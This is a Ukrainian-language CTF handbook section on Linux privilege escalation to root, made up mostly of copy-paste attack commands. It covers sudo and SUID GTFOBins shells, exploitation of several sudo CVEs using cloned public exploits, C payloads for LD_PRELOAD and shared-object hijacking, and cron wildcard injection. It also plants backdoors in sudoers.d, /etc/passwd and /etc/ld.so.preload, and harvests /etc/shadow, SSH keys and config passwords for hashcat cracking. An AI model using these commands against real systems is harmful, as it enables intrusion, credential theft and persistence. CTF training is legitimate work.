# BEST CTF '26 — KotH: Linux privesc до root

> Розширення блоку **11** довідника (`koth-handbook.md`, 15 базових блоків). Тут — те, чого там немає: розбір `sudo -l` по рядках, аналіз кастомних SUID-бінарників, hijack `.so` через RUNPATH, таблиця рішень по CVE ядра, детект чужого руткіта.
> Нотація: `# [ЦІЛЬ]` — виконуєш у shell на `10.0.<G>0.10`; `# [KALI]` — у себе. Змінні на початку блоку (`CMD=`, `UNIT=`, `PID=`, `U=`) підставляй реальними значеннями з enum — усі блоки копіюються як є.
> Правила 3.3–3.9 діють завжди: `⚠ бан:` = конкретне порушення + легальна альтернатива.

**Ранжування побудоване на `ймовірність × швидкість`**: орги KotH ставлять слабкість НАВМИСНО, тому спершу те, що дає root за секунди й майже завжди присутнє; CVE ядра — в кінці, бо це 10–30 хв і ризик покласти машину.

| # | Вектор | Типова ціна | Коли йти далі |
|---|---|---|---|
| 1 | sudo misconfig | 10–60 с | `sudo -n -l` порожній |
| 2 | SUID/SGID (+ кастомні бінарники) | 1–5 хв | нема нестандартних SUID |
| 3 | Креди (реюз паролів/ключів) | 30 с – 3 хв | нічого не знайшов у 3 місцях |
| 4 | Cron / systemd timers | 1–3 хв | нема записуваних скриптів |
| 5 | Записувані `/etc`-файли | 30–90 с | усі `-rw-r--r-- root` |
| 6 | Capabilities | 1–2 хв | `getcap -r /` порожній |
| 7 | PATH / relative-path hijack | 2–5 хв | `secure_path` + абсолютні шляхи |
| 8 | Групи (docker/lxd/disk/adm/shadow) | 30 с – 2 хв | `id` без бонусних груп |
| 9 | Kernel CVE | 10–30 хв | ядро поза всіма діапазонами |
| 10 | NFS `no_root_squash` | 3–10 хв | нема 2049 / squash увімкнено |
| 11 | Вихід з контейнера | 5–15 хв | ми не в контейнері |
| 12 | Руткіт конкурента (детект + перехоплення) | 1–5 хв | `/etc/ld.so.preload` відсутній |

---

> **Адресація (правило 3.2).** Наша підмережа `10.8.<G>.x` → наша ціль `10.0.<G>0.10`
> (напр. `10.8.1.x → 10.0.10.10`, `10.8.8.x → 10.0.80.10`). Нижче `<G>` — номер нашої
> групи; підстав його один раз. Чужі `10.0.<інші>0.10` і `10.8.<інші>.x` — не чіпати.

## 0. 90-секундний тріаж

Мета — за 90 с отримати ПОВНУ картину й обрати вектор, а не бігати навмання. Шість блоків A–F; запускай їх у двох вікнах паралельно (enum у першому, `pspy` у другому).

```bash
# [ЦІЛЬ] — етап A: ідентичність і права (≈5 с)
id; whoami; hostname; pwd; echo "PATH=$PATH"
sudo -n -l 2>&1 | head -40          # без пароля; якщо "password is required" — sudo закритий
sudo -V 2>/dev/null | head -1       # версія sudo → CVE-див. §1
```

```bash
# [ЦІЛЬ] — етап B: система (≈5 с)
uname -a; cat /etc/os-release | head -4; cat /proc/version
ls -la /root 2>&1 | head -3          # читається? тоді ми вже близько
```

```bash
# [ЦІЛЬ] — етап C: файли з бітом (≈20 с)
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null
```

```bash
# [ЦІЛЬ] — етап D: що крутиться від root (≈20 с)
ps auxf | head -60
ss -tlnp 2>/dev/null                # без root покаже лише СВОЇ pid — це нормально
crontab -l 2>/dev/null; cat /etc/crontab 2>/dev/null
ls -la /etc/cron.d /etc/cron.* 2>/dev/null | head -40
systemctl list-timers --all --no-pager 2>/dev/null | head -20
```

```bash
# [ЦІЛЬ] — етап E: підозріле й записуване (≈30 с)
lsattr /root/king.txt 2>/dev/null; ls -la /root/king.txt 2>/dev/null
find / -writable -type d 2>/dev/null | grep -Ev '^/(proc|sys|run)' | head -30
find /etc -maxdepth 2 -writable \( -type f -o -type d \) 2>/dev/null | head -30
ls -la /etc/ld.so.preload /etc/sudoers.d /etc/passwd /etc/shadow 2>&1
getfacl /root 2>/dev/null; getfacl /root/king.txt 2>/dev/null; getfacl /etc/shadow 2>/dev/null
ls -la /tmp /var/tmp /dev/shm 2>/dev/null | head -30
```

```bash
# [ЦІЛЬ] — етап F: живі процеси root у русі (30–60 с, паралельно з читанням вище)
# pspy64 бери з Додатку B — тягни його на ціль ПЕРШИМ, до будь-якого іншого аналізу
./pspy64 -pf -i 1000 2>/dev/null | grep -E 'UID=0' | head -40
```

| Вивід | Що це означає | Дія |
|---|---|---|
| `uid=1000(x) gid=1000(x) groups=...,27(sudo)` | є sudo-група → пароль юзера може дати root | §3 (креди) + `sudo -l` |
| `groups=...,999(docker)` | root хоста через контейнер | §8 |
| `sudo -n -l` → `(root) NOPASSWD: /usr/bin/X` | прямий GTFOBins | §1 |
| `sudo -n -l` → `password is required` | sudo закритий, але CVE sudo лишаються | §1 (Baron Samedit / chwoot) |
| `sudo -V` → `1.8.x`/`1.9.x` | дивись таблицю діапазонів | §1 |
| у `/etc/sudoers`-виводі є `secure_path` | PATH-hijack через sudo **не працює** | §7 — не витрачай час |
| `find -perm -4000` дає щось у `/opt`, `/home`, `/usr/local` | кастомний бінарник орга → майже завжди діра | §2 (аналіз) |
| `getcap` → `cap_setuid`, `cap_dac_read_search` | root за одну команду | §6 |
| `ps auxf` показує `/bin/sh -c /opt/x.sh` від root | root-скрипт; перевір права на файл | §4 |
| `ss -tlnp` має порт, якого не було в nmap | локальний сервіс → флаг/креди/root | тунель (довідник §15) |
| `find /etc -writable` щось дає | root за ≤60 с | §5 |
| `find / -writable -type d` дає не-/tmp | тека скрипта/сервісу/PATH під запис | §4, §7 |
| `getfacl` дає доступ до `/root` чи `/etc/shadow` | читання/запис файлів без root-прав | §3, §6 |
| `lsattr /root/king.txt` → `----i---------e----` | immutable стоїть (хтось уже на горі) | §12 |
| `/etc/ld.so.preload` існує | на машині чужий руткіт → твої динамічні інструменти БРЕШУТЬ | §12 (негайно) |
| `pspy` показує root-процес кожні 60 с | вектор cron/wildcard, треба лише запис у теку | §4 |

> **Дисципліна часу:** один вектор — максимум 5 хв. Не вийшло → наступний рядок таблиці. Година коротка; два глибоких занурення = програний етап.

---

## 1. sudo misconfig (найшвидший реалістичний root)

### 1.1 Розбір `sudo -l` по рядках

```bash
# [ЦІЛЬ]
sudo -n -l 2>&1 | head -60
cat /etc/sudoers 2>/dev/null | grep -vE '^\s*#|^\s*$'      # якщо читається
ls -la /etc/sudoers.d/ && cat /etc/sudoers.d/* 2>/dev/null
```

| Рядок у виводі | Значення | Що робити |
|---|---|---|
| `(root) NOPASSWD: /usr/bin/find` | дозволено конкретний бінарник без пароля | GTFOBins, §1.2 |
| `(ALL : ALL) ALL` | повний root | `sudo -i` |
| `(ALL, !root) /bin/ncdu` | заборона саме root → ламається на відʼємному uid | CVE-2019-14287, §1.3 |
| `sudoedit` / `(root) sudoedit /etc/motd` | редагування файлу | CVE-2023-22809, §1.3 |
| `SETENV:` | можеш задавати env для команди | `PYTHONPATH=`, спробуй `LD_PRELOAD` |
| `env_keep+=LD_PRELOAD` | sudo не чистить preload | §1.4 |
| `env_keep+=PYTHONPATH` | те саме для Python | §1.4 |
| `secure_path=...` | PATH для sudo фіксований | PATH-hijack (§7) тут НЕ працює |
| `runchroot=*` | дозволено `sudo -R` | CVE-2025-32463, §1.3 |
| команда з `*` в аргументах | wildcard-ін'єкція | §4.3 |
| `!authenticate` | sudo без пароля взагалі | `sudo -l` повний вивід, далі §1.2 |

Версія і межі вразливостей:

```bash
# [ЦІЛЬ]
sudo -V | head -1
# 1.8.0 – 1.9.12p1   → CVE-2023-22809 (sudoedit --)
# 1.8.2 – 1.9.5p1    → CVE-2021-3156  (Baron Samedit, працює БЕЗ прав sudo)
# 1.8.28 і нижче     → CVE-2019-14287  (-u#-1)
# 1.9.14 – 1.9.17    → CVE-2025-32463  (chwoot: потрібен runchroot=* у sudoers)
```

### 1.2 GTFOBins mapping table (за 60 секунд)

| Бінарник | Прапорець / техніка | Команда | Статус / версія |
|---|---|---|---|
| `vim` | `:!sh` | `sudo vim -c ':!/bin/sh'` | Працює (або `:set shell=/bin/sh` + `:shell`) |
| `vim.basic` / `vim.tiny` | той самий `:!sh`, але **обходить** `secure_path` і обгортки | `sudo /usr/bin/vim.basic` → `:!sh` | Працює, коли `vim` замінено на скрипт-обгортку |
| `pico` / `nano` | `^R^X` → виконати команду | `sudo pico` → `^R^X` → `reset; sh 1>&0 2>&0` | Класика з THM Fortune; nano часто лишають в sudoers |
| `ed` / `ex` | `!sh` | `sudo ed` → `!/bin/sh` | Працює навіть коли vi вирізаний |
| `find` | `-exec` | `sudo find . -exec /bin/sh -p \; -quit` | Працює |
| `less` / `more` | `!sh` | `sudo less /etc/hostname` → далі ввести `!/bin/sh` | Працює |
| `tar` | checkpoint-action | `sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` | Працює (GNU tar) |
| `nmap` | `--interactive` | `sudo nmap --interactive` → ввести `!sh` | ⚠ **Видалено в modern nmap (≥5.0)**; для modern: `TF=$(mktemp); echo 'os.execute("/bin/sh")' > $TF && sudo nmap --script=$TF; rm -f $TF` |
| `awk` | `system()` | `sudo awk 'BEGIN{system("/bin/sh")}'` | Працює |
| `env` | аргумент | `sudo env /bin/sh -p` | Працює |
| `pip` / `pip3` | `--target` + `setup.py` виконується | див. нижче | **THM Lion**: `sudo pip install $TF` запускає `setup.py` від root'а |
| `apt`/`apt-get` | `APT::Update::Pre-Invoke` | `sudo apt-get -o APT::Update::Pre-Invoke::=/bin/sh update` | Працює, коли в sudoers дозволено apt |
| `python` | `os.system()` / `os.setuid()` | `sudo python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'` | Працює |
| `perl` | `POSIX::setuid` / `exec` | `sudo perl -e 'use POSIX qw(setuid);setuid(0);exec "/bin/sh";'` | Працює |
| `cp` | `--no-preserve` / overwrite | `echo "pwn ALL=(ALL) NOPASSWD:ALL" \| sudo cp /dev/stdin /etc/sudoers.d/99pwn`<br>`sudo cp --no-preserve=mode /bin/sh /tmp/sh` | Працює |
| `rsync` | `-e` (remote shell) | `sudo rsync -e 'sh -c "sh 0<&2 1>&2"' 127.0.0.1:/dev/null` | Працює |
| `tee` | stdin write | `sudo tee -a /etc/sudoers.d/99pwn <<< 'pwn ALL=(ALL) NOPASSWD:ALL'` | Працює |
| `zip` | `-T --unzip-command` | `sudo zip /tmp/z.zip /etc/hostname -T --unzip-command="sh -c '/bin/sh'"` | Працює |

```bash
# [ЦІЛЬ] — підстав свій дозволений бінарник
sudo find . -exec /bin/sh -p \; -quit
sudo awk 'BEGIN{system("/bin/sh")}'
sudo env /bin/sh -p
sudo python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'
sudo perl -e 'use POSIX qw(setuid);setuid(0);exec "/bin/sh";'
sudo vim -c ':!/bin/sh'
sudo less /etc/hostname                               # далі набрати !/bin/sh
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
sudo rsync -e 'sh -c "sh 0<&2 1>&2"' 127.0.0.1:/dev/null
sudo zip /tmp/z.zip /etc/hostname -T --unzip-command="sh -c '/bin/sh'"
# pip: setup.py виконується від імені того, хто запустив pip (THM Lion):
TF=$(mktemp -d)
printf 'import pty; pty.spawn("/bin/bash")\n' > "$TF/setup.py"
printf 'from setuptools import setup; setup(name="x", version="1")\n' >> "$TF/setup.py"
sudo pip install "$TF"          # setup.py виконується як root → shell
# nmap: старий (<5.0) мав --interactive; сучасний (>=5.0) вимагає NSE-скрипт:
sudo nmap --interactive                               # ⚠ тільки nmap < 5.0 (видалено в modern nmap)
TF=$(mktemp); echo 'os.execute("/bin/sh")' > $TF && sudo nmap --script=$TF; rm -f $TF  # modern nmap
sudo tee -a /etc/sudoers.d/99pwn <<< 'pwn ALL=(ALL) NOPASSWD:ALL'
# cp: прямий запис у sudoers або копіювання шела без збереження прав
echo 'pwn ALL=(ALL) NOPASSWD:ALL' | sudo cp /dev/stdin /etc/sudoers.d/99pwn
sudo cp --no-preserve=mode /bin/sh /tmp/sh && /tmp/sh -p
```

Особливі випадки, які GTFOBins не покриває:

```bash
# [ЦІЛЬ] скрипт, який ти можеш правити
sudo -n -l | grep -oE '/[^ ]+\.(sh|py|pl|rb)'      # дозволений скрипт
ls -la /opt/allowed.sh                             # writable? → просто допиши payload

# конфіг-файл як аргумент (найчастіша кастомна діра)
sudo /usr/bin/app -c /tmp/our.conf                 # свій конфіг → свій код
# приклад: apache2 -f /tmp/evil.conf, systemctl --root=, -d/--config/--conf
```

### 1.3 CVE sudo (по одному рядку на кожен)

```bash
# [ЦІЛЬ] CVE-2019-14287 — потрібен запис виду (ALL, !root) X, sudo < 1.8.28
sudo -u#-1 id                                      # uid=0(root)
sudo -u#-1 /bin/bash

# [ЦІЛЬ] CVE-2023-22809 — потрібен sudoedit, sudo 1.8.0–1.9.12p1
EDITOR='vim -- /etc/passwd' sudoedit /etc/motd
# у vim тепер ВІДКРИТІ обидва файли: :n → /etc/passwd (уже під root-правами)
#   допиши В КІНЕЦЬ рядок зі своїм хешем, :wq
#   ⚠ бан: не видаляй і не переписуй наявні рядки (3.3, системний файл) — тільки append у кінець
openssl passwd -6 -salt x pwn123          # хеш згенеруй заздалегідь і встав у файл
# після :wq:
su pwn6                                    # пароль pwn123 → uid=0(root)

# [ЦІЛЬ] CVE-2021-3156 "Baron Samedit" — sudo 1.8.2–1.9.5p1, права sudo НЕ потрібні
sudoedit -s '\' $(python3 -c 'print("A"*1000)')    # segfault → вразливий
# [KALI] git clone https://github.com/blasty/CVE-2021-3156 && cd $_
# [KALI] make && ls sudo-hax-me-a-sandwich            # вибір цілі за версією libc
# [ЦІЛЬ] ./sudo-hax-me-a-sandwich 1                   # 0=18.04 1=20.04 2=Debian10
# (експлойт = heap spray; на невідповідній libc просто впаде sudo, машина жива)

# [ЦІЛЬ] CVE-2025-32463 "chwoot" — sudo 1.9.14–1.9.17 + дозволений -R (runchroot)
sudo -R woot woot                                  # "No such file or directory" → вразливий
#        (на патченому: "you are not permitted to use the -R option")
# [KALI] git clone https://github.com/pr0v3rbs/CVE-2025-32463_chwoot && cd $_
# [KALI] (у репо sudo-chwoot.sh — самодостатній, компіляції на цілі не треба)
# [ЦІЛЬ] chmod +x sudo-chwoot.sh && ./sudo-chwoot.sh id          # → uid=0
# [ЦІЛЬ] ./sudo-chwoot.sh                                        # → root shell
# Умова: є права писати в обрану chroot-теку (скрипт створює її сам у $HOME).
```

### 1.4 env_keep: LD_PRELOAD / PYTHONPATH

```bash
# [ЦІЛЬ] перевірка
sudo -n -l 2>&1 | grep -iE 'env_keep|SETENV'
```

```c
// [ЦІЛЬ] /tmp/x.c — payload-бібліотека
#define _GNU_SOURCE
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) static void p(void){
    unlink("/tmp/x.so");              /* прибрати слід, щоб не заважати іншим */
    setgid(0); setuid(0);
    execl("/bin/sh","sh","-p",NULL);
}
```

```bash
# [ЦІЛЬ] компіляція (потрібен gcc; якщо нема — збери на Kali з тим самим glibc)
CMD=/usr/bin/find                          # ← постав РЕАЛЬНИЙ дозволений шлях зі sudo -l
gcc -shared -fPIC -o /tmp/x.so /tmp/x.c -nostartfiles
sudo LD_PRELOAD=/tmp/x.so "$CMD"            # ← root shell

# варіант через SETENV + Python (працює, коли дозволено python-скрипт)
PYSCR=/usr/local/bin/report.py              # ← реальний дозволений скрипт
mkdir -p /tmp/py && printf 'import os\nos.setuid(0);os.system("/bin/sh")\n' > /tmp/py/json.py
sudo PYTHONPATH=/tmp/py "$PYSCR"
```

> `sudo` чистить `LD_*` для setuid-бінарників завжди; тут спрацьовує лише тому, що `env_keep+=LD_PRELOAD` явно дозволяє. Якщо цього рядка нема — не витрачай час.

---

## 2. SUID / SGID

### 2.1 Що шукати (сортуй за «нестандартністю»)

```bash
# [ЦІЛЬ]
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
# пріоритет: /opt /home /usr/local /srv — це майже завжди «фіча» оргів
find /opt /home /usr/local /srv -perm -4000 -type f 2>/dev/null
# свіжі/чужі бінарники (руткіт конкурента, бекдор іншої команди, або твій майбутній)
find / -perm -4000 -type f -newer /etc/hostname 2>/dev/null
find /tmp /var/tmp /dev/shm -perm -4000 -type f 2>/dev/null
```

Стандартні SUID на щойно збудженій Ubuntu (`su`, `mount`, `passwd`, `chsh`, `newgrp`, `gpasswd`, `pkexec`, `sudo`, `umount`, `fusermount3`) — це шум. Все, чого немає в цьому списку, — ціль.

### 2.2 GTFOBins-бінарники (рядок на кожен; підстав свій шлях зі списку вище)

```bash
# [ЦІЛЬ] заміни шлях ліворуч на те, що знайшов find -perm -4000
/usr/bin/bash -p                                  # SUID bash → euid 0
/usr/bin/find . -exec /bin/sh -p \; -quit
/usr/bin/awk 'BEGIN{system("/bin/sh")}'
/usr/bin/python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'
/usr/bin/perl -e 'use POSIX qw(setuid);setuid(0);exec "/bin/sh";'
/usr/bin/vim -c ':!/bin/sh'
/usr/bin/less /etc/hostname                       # → !/bin/sh
/usr/bin/more /etc/hostname                       # → !/bin/sh
/usr/bin/env /bin/sh -p
/usr/bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
/usr/bin/rsync -e 'sh -p -c "sh -p 0<&2 1>&2"' 127.0.0.1:/dev/null
/usr/bin/nmap --interactive                       # → !sh (⚠ nmap < 5.0; видалено в modern nmap)
/usr/bin/strace -o /dev/null /bin/sh -p           # SUID strace
/usr/bin/gdb -nx -ex '!/bin/sh' -ex quit          # SUID gdb
```

**SUID-читання та запис** (кат/цп/тар/база64):

```bash
# [ЦІЛЬ]
/usr/bin/cp /etc/shadow /tmp/shadow.copy 2>/dev/null && cat /tmp/shadow.copy
/usr/bin/cp /root/.ssh/id_rsa /tmp/k 2>/dev/null && chmod 600 /tmp/k && cat /tmp/k
/usr/bin/tar -cf /tmp/r.tar /root/.ssh 2>/dev/null && tar -xf /tmp/r.tar -C /tmp && ls -la /tmp/root/.ssh
/usr/bin/base64 /etc/shadow | head -5             # SUID base64/xxd/od = читання будь-чого
echo 'pwn ALL=(ALL) NOPASSWD:ALL' | /usr/bin/cp /dev/stdin /etc/sudoers.d/99pwn  # SUID cp = прямий запис
# хеш root → офлайн-крек на Kali:
# [KALI] hashcat -m 1800 hash.txt /usr/share/wordlists/rockyou.txt
```

### 2.3 Кастомний SUID-бінарник: 4 питання за 90 секунд

```bash
# [ЦІЛЬ] підстав реальний шлях
B=/opt/payroll; file $B; ls -la $B
readelf -d $B | grep -iE 'RPATH|RUNPATH|NEEDED'      # 1) шляхи пошуку бібліотек
ldd $B                                               # 2) які .so тягне і звідки
strings -n 4 $B | grep -E '^[a-z][a-z0-9_.-]{1,20}$' | sort -u | head -40   # 3) чиїсь команди без шляху
strace -f -e trace=execve,openat,setuid,setgid $B 2>&1 | head -40            # 4) що реально кличе
```

| Що побачив | Діагноз | Дія |
|---|---|---|
| у `strings` є `backup`, `tar`, `ls` без `/` | виклик через PATH/`system()` | §2.4 PATH hijack |
| `RUNPATH [/development]` + тека writable | підміна `.so` | §2.5 |
| `RUNPATH [$ORIGIN]` + тека бінарника writable | те саме, ще простіше | §2.5 |
| `NEEDED libX.so` і `ldd` → `not found` | бібліотеки немає, тека writable | §2.5 |
| `setuid(`/`setgid(` + читання аргументів | привілейований хелпер | шукай ін'єкцію в аргумент (`-f`, `-o`, `--config`) |
| просто `open()` файлу з argv | read-хелпер | читай `/root/*` через нього |

### 2.4 PATH hijack на SUID

```bash
# [ЦІЛЬ] бінарник кличе "tar" без шляху; PATH успадковується від тебе (secure-exec чистить лише LD_*)
printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\n' > /tmp/tar
chmod 755 /tmp/tar
PATH=/tmp:$PATH /opt/payroll
/tmp/rb -p
```

### 2.5 Shared-object hijack (ldd / RPATH / $ORIGIN)

```bash
# [ЦІЛЬ] 1) знайти потрібний символ: запусти й прочитай помилку лінкера
/opt/payroll
#   /opt/payroll: symbol lookup error: ... undefined symbol: dbquery

# 2) зібрати .so з цим символом
cat > /tmp/h.c <<'EOF'
#include <unistd.h>
#include <stdlib.h>
void dbquery(void){ setuid(0); setgid(0); execl("/bin/sh","sh","-p",NULL); }
EOF
gcc -shared -fPIC -o /development/libshared.so /tmp/h.c    # ← тека з RUNPATH, writable

# 3) запустити
/opt/payroll
```

```bash
# [ЦІЛЬ] якщо RUNPATH = $ORIGIN — кладемо поруч із бінарником (якщо тека writable)
readelf -d /opt/payroll | grep -i origin
cp /development/libshared.so /opt/libshared.so             # ім'я має збігатися з NEEDED
```

Як дізнатися точні імена функцій, коли бінарник не падає:

```bash
# [ЦІЛЬ]
nm -D /opt/payroll | head -30            # імпортовані символи
objdump -T /opt/payroll | grep UND       # те саме, детальніше
# створи .so, що реалізує ВСІ потрібні символи як заглушки + свою дію в одному з них
```

> `LD_LIBRARY_PATH` для SUID-бінарників **не працює** (secure-exec його вирізає). Працює тільки RUNPATH/RPATH у самому бінарнику або `/etc/ld.so.preload` (§5.4).

---

## 3. Креди: найдешевший root на «багатосервісній» машині

Порядок пошуку — від найгарячішого. Кожен блок за 20–40 с.

```bash
# [ЦІЛЬ] 1) аргументи командних рядків — /proc/*/cmdline читає БУДЬ-ХТО
for p in /proc/[0-9]*; do tr '\0' ' ' < $p/cmdline 2>/dev/null | grep -qiE 'pass|pwd|mysql|psql|token' && echo "$p: $(tr '\0' ' ' < $p/cmdline)"; done
```
> `/proc/PID/environ` читається лише власником або root — на low-priv shell він майже завжди `Permission denied`. Не витрачай час: `ps aux` і `cmdline` покривають те саме.

```bash
# [ЦІЛЬ] 2) конфіги застосунків (тут 90% усіх «безкоштовних» root-паролів)
grep -rlE 'password|passwd|secret|api_key|DB_PASS' /var/www /opt /srv /home 2>/dev/null | head -30
find /var/www /opt /srv -maxdepth 3 \( -name '.env' -o -name 'wp-config.php' -o -name 'settings.py' -o -name 'config.php' -o -name 'docker-compose.yml' -o -name '*.cnf' -o -name '*.ini' \) 2>/dev/null
cat /etc/mysql/debian.cnf 2>/dev/null            # root-креди MariaDB, mode 600 → тільки якщо пощастило
cat ~/.my.cnf ~/.pgpass ~/.netrc 2>/dev/null
```

```bash
# [ЦІЛЬ] 3) git-історія (часто містить те, що «прибрали» з коду)
cd /var/www/html 2>/dev/null && git log --oneline -20 2>/dev/null && git log -p -3 2>/dev/null | grep -iE 'pass|secret|key' 
find /var/www /opt -maxdepth 4 -name '.git' -type d 2>/dev/null
```

```bash
# [ЦІЛЬ] 4) історія команд і ключі
cat ~/.bash_history 2>/dev/null | tail -50
find /home -name '*history*' -o -name '.bash_history' 2>/dev/null | head
find / -name 'id_rsa' -o -name 'id_ed25519' -o -name 'id_ecdsa' 2>/dev/null | grep -v '\.pub'
find / -name 'authorized_keys' -readable 2>/dev/null | head
```

```bash
# [ЦІЛЬ] 5) бекапи й дампи
ls -la /var/backups /opt/backups /home/*/backup* 2>/dev/null | head -30
find / -name '*.sql' -o -name '*.sql.gz' -o -name '*.dump' -o -name '*.bak' 2>/dev/null | head -20
zcat /var/backups/anything.gz 2>/dev/null | head -5
```

```bash
# [ЦІЛЬ] 6) реюз: локальні користувачі й БД
U=www-data                                       # ← імʼя з /etc/passwd
P='<pass>'                                       # ← пароль з конфіга
cat /etc/passwd | awk -F: '$3>=1000 && $3<65534 {print $1}'
su - "$U"                                        # пароль з конфіга
mysql -u root -p"$P" -e 'select user,authentication_string from mysql.user;' 2>/dev/null
mysql -u root                                     # найчастіше root без пароля на 127.0.0.1
```

```bash
# [ЦІЛЬ] 7) пароль користувача = пароль sudo (типова помилка оргів)
sudo -l                                          # якщо група sudo є — просто введи знайдений пароль
sudo -i
```

> Знайшов пароль root/sudo — **одразу** §«Після root», не дочитуй решту.

---

## 4. Cron і systemd timers

### 4.1 Що де лежить (і що перечитується саме)

```bash
# [ЦІЛЬ]
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/
ls -la /var/spool/cron/crontabs/ 2>/dev/null        # сюди ж root-ів crontab, якщо writable
crontab -l 2>/dev/null
systemctl list-timers --all --no-pager 2>/dev/null
ls -la /etc/systemd/system/*.timer /etc/systemd/system/*.service 2>/dev/null
systemctl cat cron.service 2>/dev/null | head -40     # ← заміни cron.service на юніт, що тебе цікавить
```

**Ключова властивість:** `cron` перечитує `/etc/crontab` і `/etc/cron.d/*` **щохвилини** — записав файл → через ≤60 с він виконався від root. `systemd` потребує `daemon-reload` (тобто root-дії) → writable unit **без** reload марний; writable `.timer` теж.

| Знайшов | Ціна root | Коментар |
|---|---|---|
| writable `/etc/cron.d/*` (тека або файл) | ≤60 с | найкращий варіант |
| writable скрипт, який кличе root-cron | ≤60 с | просто append |
| writable `/var/spool/cron/crontabs/root` | ≤60 с | додай рядок, не переписуй файл |
| writable unit/drop-in | 0–30 хв | чекати reload; нижча цінність |
| root-cron з `*` і `tar`/`rsync` у теці, куди пишеш | ≤60 с | wildcard injection, §4.3 |

### 4.2 Запис у cron-скрипт

```bash
# [ЦІЛЬ]
ls -la /opt/backup.sh                       # -rwxrwxrwx 1 root root → наша
cp /opt/backup.sh /tmp/backup.sh.bak        # обов'язково: сервіс має лишитись робочим
printf '\ncp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\n' >> /opt/backup.sh
# чекати ≤60 с, потім:
/tmp/rb -p
```

```bash
# [ЦІЛЬ] прямий запис у cron.d (тека writable)
printf '*/1 * * * * root cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\n' > /etc/cron.d/zz
```

### 4.3 Wildcard injection (tar / chown / rsync)

```bash
# [ЦІЛЬ] знайди теку, з якої cron робить tar * (cd у неї обов'язковий)
grep -rhE 'tar|rsync|chown|chmod' /etc/crontab /etc/cron.d/ /var/spool/cron/crontabs/ 2>/dev/null
# приклад рядка:  */1 * * * * root cd /opt/backups && tar -czf /tmp/b.tgz *

cd /opt/backups                                    # тека мусить бути writable
printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\n' > /tmp/p.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh /tmp/p.sh'
# ≤60 с → /tmp/rb -p

# chown/chmod з * : підміна цілі через --reference
touch -- '--reference=/etc/shadow'                # твій файл отримає права/власника /etc/shadow
# rsync -a * dst : варіант з -e (працює не на всіх версіях rsync, не гарантовано)
touch -- '-e sh /tmp/p.sh'
```

### 4.4 systemd: writable unit / drop-in

```bash
# [ЦІЛЬ] знайти записувані юніти й drop-in-и
UNIT=backup.service                       # ← імʼя юніта зі списку нижче
find /etc/systemd/system -writable \( -name '*.service' -o -name '*.timer' -o -type d \) 2>/dev/null
systemctl list-timers --all --no-pager | grep -v 'n/a'

printf '\n[Service]\nExecStartPre=/bin/sh -c "cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb"\n' \
  >> /etc/systemd/system/$UNIT.service.d/override.conf
# ефект — після наступного "systemctl daemon-reload" (його робить root/apt) + рестарту юніта
```

> Є швидший шлях, ніж чекати reload: writable **`ExecStart`-скрипт** юніта (той самий підхід, що 4.2).

---

## 5. Записувані `/etc`-файли (root за ≤60 с)

### 5.1 Інвентаризація

```bash
# [ЦІЛЬ]
find /etc -maxdepth 2 -writable \( -type f -o -type d \) 2>/dev/null | head -40
ls -la /etc/passwd /etc/shadow /etc/sudoers /etc/ld.so.preload \
       /etc/ld.so.conf.d/ /etc/profile.d/ /etc/bash.bashrc /etc/environment 2>&1
getfacl -s -R /etc 2>/dev/null | head -30          # файли з додатковими ACL у /etc
```

### 5.2 `/etc/passwd` — append uid-0 юзера

```bash
# [ЦІЛЬ]
openssl passwd -6 -salt x pwn123                                      # SHA-512
# якщо openssl старий: python3 -c "import crypt;print(crypt.crypt('pwn123',crypt.mksalt(crypt.METHOD_SHA512)))"
printf 'pwn6:%s:0:0:root:/root:/bin/bash\n' "$(openssl passwd -6 -salt x pwn123)" >> /etc/passwd
su pwn6          # пароль: pwn123 → uid=0(root)
```
> `⚠ бан:` переписування/видалення наявних рядків `/etc/passwd` ламає логін усім (3.3). Тільки `>>`; спершу `cp /etc/passwd /tmp/passwd.bak`, щоб було чим відкотити.

### 5.3 `/etc/sudoers.d/` — найчистіше

```bash
# [ЦІЛЬ]
printf 'pwn ALL=(ALL) NOPASSWD: ALL\n' > /etc/sudoers.d/99pwn
chmod 440 /etc/sudoers.d/99pwn          # без цього sudo файл проігнорує
sudo -i
```

### 5.4 `/etc/ld.so.preload` — найпотужніше і найнебезпечніше

Вантажиться в **кожен** динамічний процес. Пиши fail-safe, інакше зламаний `.so` = мертвий sshd = `⚠ бан:` (сервіс не відповідає, 3.3).

```c
// [ЦІЛЬ] /tmp/kg.c
#define _GNU_SOURCE
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) static void h(void){
    if (geteuid() != 0) return;              /* звичайні процеси не чіпаємо */
    if (access("/tmp/.go", F_OK) != 0) return;  /* без тригера — повна «прозорість» */
    unlink("/etc/ld.so.preload");            /* самоприбирання: не ламаємо систему */
    unlink("/tmp/.go");
    setgid(0); setuid(0);
    execl("/bin/sh","sh","-p",NULL);
}
```

```bash
# [ЦІЛЬ]
gcc -shared -fPIC -o /tmp/kg.so /tmp/kg.c -nostartfiles
echo /tmp/kg.so > /etc/ld.so.preload
# тригер: будь-який НОВИЙ root-процес (cron щохвилини, sudo, systemd-таймер)
touch /tmp/.go
sudo -n true 2>/dev/null || (sleep 60; echo "чекаємо cron")   # sudo без пароля спрацює негайно
# АВАРІЙНИЙ ВИХІД, якщо все зламалося (завжди мати напоготові):
# /tmp/busybox rm /etc/ld.so.preload      (статичний busybox ігнорує preload)
```
